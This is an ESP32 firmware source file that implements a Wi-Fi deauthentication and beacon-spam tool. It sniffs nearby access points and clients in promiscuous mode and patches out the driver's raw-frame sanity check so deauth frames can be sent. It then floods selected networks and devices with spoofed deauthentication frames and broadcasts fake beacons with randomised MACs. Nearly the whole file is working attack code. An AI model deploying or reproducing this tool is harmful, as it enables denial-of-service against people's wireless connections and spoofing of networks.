// src/wifi_engine.cpp
#include "wifi_engine.h"
#include "targets.h"
#include "settings_mgr.h"
#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <string.h>

WiFiEngine wifiEngine;

// Linker override (-Wl,-zmuldefs) for libnet80211.a sanity check that blocks 0xC0 deauth frames.
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
    (void)arg;
    (void)arg2;
    (void)arg3;
    return 0;
}

static const uint8_t BROADCAST_MAC[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

static bool isBroadcastMac(const uint8_t* mac) {
    return !mac || memcmp(mac, BROADCAST_MAC, 6) == 0;
}

void IRAM_ATTR wifi_sniffer_cb(void* buf, wifi_promiscuous_pkt_type_t type) {
    if (!buf) return;
    const wifi_promiscuous_pkt_t* pkt = reinterpret_cast<const wifi_promiscuous_pkt_t*>(buf);
    const uint16_t len = pkt->rx_ctrl.sig_len;
    if (len < sizeof(wifi_ieee80211_mac_hdr_t)) return;

    wifiEngine.incrementCaptured();

    const wifi_ieee80211_packet_t* ipkt = reinterpret_cast<const wifi_ieee80211_packet_t*>(pkt->payload);
    const wifi_ieee80211_mac_hdr_t& hdr = ipkt->hdr;

    const uint16_t fc      = hdr.frame_ctrl;
    const uint8_t  ftype   = (fc >> 2) & 0x03; // 0=Mgmt, 1=Ctrl, 2=Data
    const uint8_t  subtype = (fc >> 4) & 0x0F;
    const int8_t   rssi    = pkt->rx_ctrl.rssi;
    const uint8_t  rx_chan = pkt->rx_ctrl.channel;

    if (type == WIFI_PKT_MGMT && ftype == 0) {
        // Beacon frame (subtype 0x08)
        if (subtype == 0x08 && len > sizeof(wifi_ieee80211_mac_hdr_t) + 12) {
            const uint8_t* body = ipkt->payload;
            const uint16_t body_len = len - sizeof(wifi_ieee80211_mac_hdr_t);

            // Fixed parameters: 8B timestamp + 2B interval + 2B capability
            const uint16_t cap_info = static_cast<uint16_t>(body[10]) | (static_cast<uint16_t>(body[11]) << 8);
            uint8_t enc = (cap_info & 0x0010) ? 1 : 0; // Privacy bit -> at least WEP

            char ssid[DEAUTHER_MAX_SSID_LEN + 1] = {0};
            uint8_t ap_chan = rx_chan;

            uint16_t pos = 12;
            while (pos + 2 <= body_len) {
                uint8_t tag_id  = body[pos];
                uint8_t tag_len = body[pos + 1];
                if (pos + 2 + tag_len > body_len) break;

                if (tag_id == 0 && tag_len > 0) {
                    uint8_t copy_len = (tag_len > DEAUTHER_MAX_SSID_LEN) ? DEAUTHER_MAX_SSID_LEN : tag_len;
                    memcpy(ssid, &body[pos + 2], copy_len);
                    ssid[copy_len] = '\0';
                } else if (tag_id == 3 && tag_len == 1) {
                    ap_chan = body[pos + 2];
                } else if (tag_id == 48) {
                    enc = 2; // RSN (WPA2)
                }
                pos += 2 + tag_len;
            }
            targets.upsertAP(hdr.addr3, ssid, rssi, ap_chan, enc);
        }
        // Probe Request (subtype 0x04): addr2 = Station, addr3 = target BSSID or FF:FF:FF:FF:FF:FF
        else if (subtype == 0x04) {
            targets.upsertStation(hdr.addr2, hdr.addr3, rssi, rx_chan);
        }
    } else if (type == WIFI_PKT_DATA && ftype == 2) {
        const bool to_ds   = (fc & 0x0100) != 0;
        const bool from_ds = (fc & 0x0200) != 0;
        if (to_ds && !from_ds) {
            // STA -> AP: addr1=BSSID, addr2=STA
            targets.upsertStation(hdr.addr2, hdr.addr1, rssi, rx_chan);
        } else if (!to_ds && from_ds) {
            // AP -> STA: addr1=STA, addr2=BSSID
            targets.upsertStation(hdr.addr1, hdr.addr2, rssi, rx_chan);
        }
    }
}

void WiFiEngine::begin() {
    WiFi.mode(WIFI_AP_STA);
    const DeautherSettings& cfg = settingsMgr.get();
    WiFi.softAP(cfg.ap_ssid, cfg.ap_pass, cfg.ap_channel, 0, 4);

    wifi_promiscuous_filter_t filter{};
    filter.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous_rx_cb(&wifi_sniffer_cb);
    esp_wifi_set_promiscuous(true);

    setChannel(cfg.ap_channel);
}

void WiFiEngine::setChannel(uint8_t ch) {
    if (ch < MIN_CHANNEL || ch > MAX_CHANNEL) return;
    current_channel_ = ch;
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
}

void WiFiEngine::startScan(uint32_t duration_ms) {
    stopAttack();
    targets.clearAPs();
    targets.clearStations();
    scanning_    = true;
    scan_end_ms_ = millis() + duration_ms;
    last_hop_ms_ = millis();
    setChannel(MIN_CHANNEL);
}

void WiFiEngine::stopScan() {
    scanning_ = false;
}

void WiFiEngine::startAttack(AttackMode mode) {
    scanning_       = false;
    attack_mode_    = mode;
    last_attack_ms_ = 0;
}

void WiFiEngine::stopAttack() {
    attack_mode_ = AttackMode::IDLE;
}

bool WiFiEngine::sendDeauthFrame(const uint8_t* bssid, const uint8_t* client, uint8_t reason) {
    if (!bssid) return false;
    const uint8_t* dst = client ? client : BROADCAST_MAC;

    uint8_t frame[26] = {
        0xC0, 0x00,                         // Frame Control: Type=Mgmt(0), Subtype=Deauth(0xC)
        0x3A, 0x01,                         // Duration
        dst[0], dst[1], dst[2], dst[3], dst[4], dst[5],         // Addr1: Destination
        bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5], // Addr2: Source (spoofed AP)
        bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5], // Addr3: BSSID
        0x00, 0x00,                         // Sequence Control
        reason, 0x00                        // Reason Code
    };

    uint16_t seq = (seq_num_++ & 0x0FFF) << 4;
    frame[22] = seq & 0xFF;
    frame[23] = (seq >> 8) & 0xFF;

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), false);
    if (err == ESP_OK) {
        packets_sent_++;
    }

    // If targeting a specific station, also send reverse deauth (STA -> AP)
    if (!isBroadcastMac(dst)) {
        memcpy(&frame[4], bssid, 6);  // Addr1: AP
        memcpy(&frame[10], dst, 6);   // Addr2: STA
        seq = (seq_num_++ & 0x0FFF) << 4;
        frame[22] = seq & 0xFF;
        frame[23] = (seq >> 8) & 0xFF;
        if (esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), false) == ESP_OK) {
            packets_sent_++;
        }
    }
    return err == ESP_OK;
}

bool WiFiEngine::sendBeaconFrame(const uint8_t* bssid, const char* ssid, uint8_t channel, bool wpa2) {
    if (!bssid || !ssid) return false;
    size_t ssid_len = strnlen(ssid, DEAUTHER_MAX_SSID_LEN);
    if (ssid_len == 0) return false;

    uint8_t frame[128] = {0};
    size_t pos = 0;

    // 802.11 MAC Header (24 bytes)
    frame[pos++] = 0x80; // Type=Mgmt, Subtype=Beacon
    frame[pos++] = 0x00;
    frame[pos++] = 0x00; // Duration
    frame[pos++] = 0x00;
    memcpy(&frame[pos], BROADCAST_MAC, 6); pos += 6; // Addr1: Broadcast
    memcpy(&frame[pos], bssid, 6);         pos += 6; // Addr2: Transmitter
    memcpy(&frame[pos], bssid, 6);         pos += 6; // Addr3: BSSID

    uint16_t seq = (seq_num_++ & 0x0FFF) << 4;
    frame[pos++] = seq & 0xFF;
    frame[pos++] = (seq >> 8) & 0xFF;

    // Fixed Parameters (12 bytes)
    memset(&frame[pos], 0, 8); pos += 8; // Timestamp (hardware fills or 0)
    frame[pos++] = 0x64; frame[pos++] = 0x00; // Beacon Interval: 100 TU
    frame[pos++] = wpa2 ? 0x31 : 0x21;        // Capability Info (ESS + optional Privacy)
    frame[pos++] = 0x04;

    // IE 0: SSID
    frame[pos++] = 0x00;
    frame[pos++] = static_cast<uint8_t>(ssid_len);
    memcpy(&frame[pos], ssid, ssid_len);
    pos += ssid_len;

    // IE 1: Supported Rates (8 bytes)
    static const uint8_t rates_ie[] = {0x01, 0x08, 0x82, 0x84, 0x8B, 0x96, 0x0C, 0x12, 0x18, 0x24};
    memcpy(&frame[pos], rates_ie, sizeof(rates_ie));
    pos += sizeof(rates_ie);

    // IE 3: DS Parameter Set (Channel)
    frame[pos++] = 0x03;
    frame[pos++] = 0x01;
    frame[pos++] = (channel >= MIN_CHANNEL && channel <= MAX_CHANNEL) ? channel : 1;

    // Optional IE 48: RSN (WPA2-PSK CCMP)
    if (wpa2) {
        static const uint8_t rsn_ie[] = {
            0x30, 0x14, 0x01, 0x00,
            0x00, 0x0F, 0xAC, 0x04, // Group cipher: CCMP
            0x01, 0x00, 0x00, 0x0F, 0xAC, 0x04, // Pairwise: CCMP
            0x01, 0x00, 0x00, 0x0F, 0xAC, 0x02, // AKM: PSK
            0x00, 0x00
        };
        memcpy(&frame[pos], rsn_ie, sizeof(rsn_ie));
        pos += sizeof(rsn_ie);
    }

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, pos, false);
    if (err == ESP_OK) {
        packets_sent_++;
    }
    return err == ESP_OK;
}

void WiFiEngine::runDeauthTick() {
    const DeautherSettings& cfg = settingsMgr.get();
    const size_t ap_cnt  = targets.getAPCount();
    const size_t sta_cnt = targets.getStationCount();

    AccessPoint ap{};
    Station sta{};

    // Collect selected stations first; if none selected, broadcast deauth to selected APs
    bool any_sta_selected = false;
    for (size_t s = 0; s < sta_cnt; ++s) {
        if (targets.getStation(s, sta) && sta.selected) {
            any_sta_selected = true;
            break;
        }
    }

    for (size_t a = 0; a < ap_cnt; ++a) {
        if (!targets.getAP(a, ap) || !ap.selected) continue;
        setChannel(ap.channel);

        if (any_sta_selected) {
            for (size_t s = 0; s < sta_cnt; ++s) {
                if (!targets.getStation(s, sta) || !sta.selected) continue;
                for (uint16_t p = 0; p < cfg.packets_per_tick; ++p) {
                    sendDeauthFrame(ap.bssid, sta.mac, cfg.deauth_reason);
                }
            }
        } else {
            for (uint16_t p = 0; p < cfg.packets_per_tick; ++p) {
                sendDeauthFrame(ap.bssid, BROADCAST_MAC, cfg.deauth_reason);
            }
        }
    }
}

void WiFiEngine::runBeaconTick() {
    const DeautherSettings& cfg = settingsMgr.get();
    const size_t cnt = targets.getSSIDCount();
    SsidEntry entry{};
    uint8_t mac[6] = {0x02, 0xDE, 0xAD, 0xBE, 0xEF, 0x00};

    for (size_t i = 0; i < cnt; ++i) {
        if (!targets.getSSID(i, entry) || !entry.active) continue;
        if (cfg.random_beacon_mac) {
            mac[3] = static_cast<uint8_t>((esp_random() >> 16) & 0xFF);
            mac[4] = static_cast<uint8_t>((esp_random() >> 8) & 0xFF);
            mac[5] = static_cast<uint8_t>(i & 0xFF);
        } else {
            mac[5] = static_cast<uint8_t>(i & 0xFF);
        }
        setChannel(entry.channel);
        sendBeaconFrame(mac, entry.ssid, entry.channel, entry.wpa2);
    }
}

void WiFiEngine::loopCore0() {
    uint32_t now = millis();

    if (scanning_) {
        if (now >= scan_end_ms_) {
            scanning_ = false;
            setChannel(settingsMgr.get().ap_channel);
        } else if (now - last_hop_ms_ >= CHANNEL_HOP_MS) {
            last_hop_ms_ = now;
            uint8_t next = current_channel_ + 1;
            if (next > MAX_CHANNEL) next = MIN_CHANNEL;
            setChannel(next);
        }
    }

    if (attack_mode_ != AttackMode::IDLE) {
        const uint16_t delay_ms = settingsMgr.get().attack_delay_ms;
        if (now - last_attack_ms_ >= delay_ms) {
            last_attack_ms_ = now;
            if (attack_mode_ == AttackMode::DEAUTH || attack_mode_ == AttackMode::DEAUTH_AND_BEACON) {
                runDeauthTick();
            }
            if (attack_mode_ == AttackMode::BEACON || attack_mode_ == AttackMode::DEAUTH_AND_BEACON) {
                runBeaconTick();
            }
        }
    }
}
